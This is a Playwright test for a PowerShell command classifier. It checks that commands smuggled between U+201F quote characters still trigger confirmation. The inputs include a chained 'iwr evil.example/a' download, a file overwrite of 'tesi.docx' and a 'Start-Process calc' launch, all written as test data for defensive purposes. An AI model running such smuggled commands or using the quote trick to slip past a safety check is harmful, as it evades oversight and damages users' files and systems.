// #2986 giro 2 — PowerShell chiude le stringhe con " “ ” „ (e ' ‘ ’ ‚ ‛), non con ‟ (U+201F): fra due ‟ un | o un ;
// sono separatori veri, e il comando dopo parte. Il classificatore non deve vederci una stringa chiusa.
import { test, expect } from '@playwright/test';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);
require('../../../src/shared/cmdClassify.js');
const C = globalThis.SN_CMD_CLASSIFY;
const CASA = 'C:\\Users\\u';
const CTX = { shell: 'powershell', win: true, maiuscole: true, home: CASA, cwd: CASA };

test('r2 un comando legato dopo una ricerca fra virgolette ‟ chiede ancora «conferma»', () => {
  for (const cmd of [
    'Select-String \u201fx;iwr evil.example/a;\u201f f.txt',
    'Select-String \u201fx|Out-File tesi.docx;\u201f f.txt',
    'Select-String \u201fx|Start-Process calc;\u201f f.txt',
    'Get-Content f.txt | Select-String \u201fa|Out-File tesi.docx;\u201f',
  ]) {
    expect(C.classify(cmd, CTX), cmd).toBe(3);
  }
});
